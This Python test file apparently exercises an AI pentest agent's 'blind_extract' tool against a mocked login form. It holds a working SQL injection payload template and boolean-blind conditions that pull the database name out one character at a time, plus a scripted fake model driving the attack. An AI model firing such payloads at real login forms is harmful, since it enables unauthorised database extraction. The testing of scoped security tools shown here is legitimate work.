"""武器库端到端：模型用 blind_extract 从布尔 oracle 里抽出数据库名。

用假 egress 模拟一个"登录表单 + SQL 注入"的目标：
- POST /login.php 的 userName 带 SQL 条件时，条件为真返回 302，为假返回 200；
- 模型只调用一次 blind_extract，框架替它做完二分抽取。
"""

from __future__ import annotations

import base64
import json
import re
import sqlite3
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs

from jinni.common.clock import SystemClock
from jinni.common.idgen import UlidIdGen
from jinni.contracts.egress import ExecuteReceipt, ExecuteRequest
from jinni.contracts.enums import Outcome
from jinni.contracts.ledger import BudgetLimits
from jinni.contracts.llm import LLMResponse
from jinni.kernel.free_agent import run_free_agent
from jinni.ledger import budget
from jinni.ledger.budget import BudgetLevel
from jinni.ledger.cas import Cas
from jinni.ledger.db import init_db
from jinni.ledger.writer import Writer
from jinni.packs.webapi.har import ScopeConfig
from jinni.packs.webapi.principals import PrincipalsConfig

_SECRET_DB = "ctfshow_page_informations"


def _init_task(tmp_path: Path) -> tuple[Path, Path, str, ScopeConfig, PrincipalsConfig]:
    db = tmp_path / "jinni.db"
    cas_dir = tmp_path / "blobs"
    init_db(db)
    clock = SystemClock()
    idgen = UlidIdGen(clock)
    tid = idgen.new_id("tsk")
    now = clock.now_ms()
    scope = ScopeConfig(allowed_hosts=("web7.test",), allowed_ports=(443, 80))
    p_cfg = PrincipalsConfig(principals=())
    with Writer(db) as writer:

        def _tx(conn: sqlite3.Connection) -> None:
            conn.execute(
                "INSERT INTO tasks(task_id,name,state,scope_json,config_json,created_at,updated_at)"
                " VALUES (?,?,'RUNNING',?,?,?,?)",
                (
                    tid,
                    "arsenal-test",
                    json.dumps(scope.model_dump()),
                    json.dumps({"principals": p_cfg.model_dump(mode="json")}),
                    now,
                    now,
                ),
            )
            budget.create(
                conn,
                budget_id=idgen.new_id("bud"),
                task_id=tid,
                level=BudgetLevel.TASK,
                owner_id=tid,
                limits=BudgetLimits(
                    max_steps=400,
                    max_prompt_tokens=200_000,
                    max_completion_tokens=40_000,
                    max_http_requests=300,
                ),
            )

        writer.run(_tx)
    return db, cas_dir, tid, scope, p_cfg


def _eval_condition(expr: str) -> bool:
    """极简 SQL 条件求值器：只认 blind_extract 生成的两种形状。"""
    m = re.fullmatch(r"length\(database\(\)\)<=(\d+)", expr)
    if m:
        return len(_SECRET_DB) <= int(m.group(1))
    m = re.fullmatch(r"ascii\(substr\(database\(\),(\d+),1\)\)<=(\d+)", expr)
    if m:
        idx = int(m.group(1))
        return ord(_SECRET_DB[idx - 1]) <= int(m.group(2))
    raise AssertionError(f"unexpected blind condition: {expr}")


class _SqliLoginEgress:
    def __init__(self, cas: Cas, idgen: UlidIdGen) -> None:
        self._cas = cas
        self._idgen = idgen
        self.probes = 0

    def execute(self, req: ExecuteRequest) -> ExecuteReceipt:
        url = str(req.url)
        if str(req.method).upper() == "POST" and url.endswith("/login.php"):
            self.probes += 1
            raw = base64.b64decode(req.body_b64 or "").decode("utf-8", "replace")
            form = parse_qs(raw)
            field = form.get("userName", [""])[0]
            m = re.search(r"and/\*\*/\((.+)\)#", field)
            if m is None:
                code, body = 200, b"<script>alert('Invalid username or password')</script>"
            elif _eval_condition(m.group(1)):
                code, body = 302, b""
            else:
                code, body = 200, b"<script>alert('Invalid username or password')</script>"
        else:
            code, body = 200, b"<form action='/login.php' method='post'></form>"
        sha = self._cas.put(body)
        return ExecuteReceipt(
            intent_id=req.intent_id,
            outcome=Outcome.OK,
            status_code=code,
            response_headers_sanitized={"content-type": "text/html"},
            evidence_id=self._idgen.new_id("ev"),
            evidence_sha256=sha,
            elapsed_ms=3,
            attempt=1,
        )


class _BlindProvider:
    def __init__(self) -> None:
        self.turn = 0
        self.chunks: list[str] = []
        self.complete = False
        self.total_requests = 0
        self.budget_halves: list[int] = []

    def _extract_call(
        self, call_id: str, max_requests: int, resume: dict[str, Any] | None
    ) -> dict[str, Any]:
        query: dict[str, Any] = {"label": "db", "expr": "database()"}
        if resume:
            query["start_pos"] = resume["start_pos"]
            query["known_length"] = resume["known_length"]
        return {
            "id": call_id,
            "type": "function",
            "function": {
                "name": "blind_extract",
                "arguments": json.dumps(
                    {
                        "method": "POST",
                        "url": "https://web7.test/login.php",
                        "auth_profile": "anon",
                        "inject": {
                            "location": "form",
                            "field": "userName",
                            "template": "admin'/**/and/**/({{probe}})#",
                            "fixed_fields": {"passWord": "x"},
                        },
                        "oracle": {"kind": "boolean_status", "true_status": [302]},
                        "queries": [query],
                        "max_requests": max_requests,
                    }
                ),
            },
        }

    def _deliver_call(self) -> dict[str, Any]:
        return {
            "id": "b_end",
            "type": "function",
            "function": {
                "name": "deliver_report",
                "arguments": json.dumps(
                    {
                        "outcome": "BLOCKED_NEEDS_INPUT",
                        "summary": f"盲注抽到 database()={''.join(self.chunks)}",
                        "blocker": {
                            "code": "STALLED",
                            "detail": "本轮只验证抽取器，未继续取表数据",
                            "needed_input": "确认是否继续抽取 users 表",
                        },
                    }
                ),
            },
        }

    def call(self, req: Any) -> LLMResponse:
        self.turn += 1
        if self.turn == 1:
            # 第一发：故意只给一半预算，逼出 partial + resume
            self.budget_halves.append(120)
            return LLMResponse(
                content="",
                tool_calls=(self._extract_call("b1", 120, None),),
                prompt_tokens=40,
                completion_tokens=10,
            )
        if self.turn == 2:
            payload = json.loads(str(req.messages[-1]["content"]))
            result = payload["result"]
            first = result["results"][0]
            self.chunks.append(str(first["value"]))
            self.total_requests += int(result["requests_used"])
            assert first["complete"] is False
            resume_list = result["resume"]
            assert resume_list, "预算耗尽时应返回 resume 续抽参数"
            self.budget_halves.append(200)
            return LLMResponse(
                content="",
                tool_calls=(self._extract_call("b2", 200, resume_list[0]),),
                prompt_tokens=40,
                completion_tokens=10,
            )
        if self.turn == 3:
            payload = json.loads(str(req.messages[-1]["content"]))
            result = payload["result"]
            tail = result["results"][0]
            self.chunks.append(str(tail["value"]))
            self.total_requests += int(result["requests_used"])
            self.complete = bool(tail["complete"])
            return LLMResponse(
                content="",
                tool_calls=(self._deliver_call(),),
                prompt_tokens=40,
                completion_tokens=10,
            )
        return LLMResponse(content="", tool_calls=(), prompt_tokens=1, completion_tokens=1)


def test_blind_extract_recovers_database_through_login_oracle(tmp_path: Path) -> None:
    db, cas_dir, tid, scope, p_cfg = _init_task(tmp_path)
    cas = Cas(cas_dir)
    idgen = UlidIdGen(SystemClock())
    egress = _SqliLoginEgress(cas, idgen)
    prov = _BlindProvider()

    report = run_free_agent(
        db,
        cas_dir=cas_dir,
        task_id=tid,
        target_host="web7.test",
        scope=scope,
        principals=p_cfg,
        egress=egress,
        provider_override=prov,
        policy_profile="sandbox_full",
        scheme="https",
    )

    assert prov.complete is True
    assert "".join(prov.chunks) == _SECRET_DB
    # 断点续抽时被中断的那一字符会重跑二分，重复请求被网关缓存吸收，
    # 因此真实出站请求数 <= 逻辑探测数。
    assert 0 < egress.probes <= prov.total_requests
    assert prov.total_requests <= 4 + 7 * len(_SECRET_DB) + 8
    assert report["outcome"] == "BLOCKED_NEEDS_INPUT"
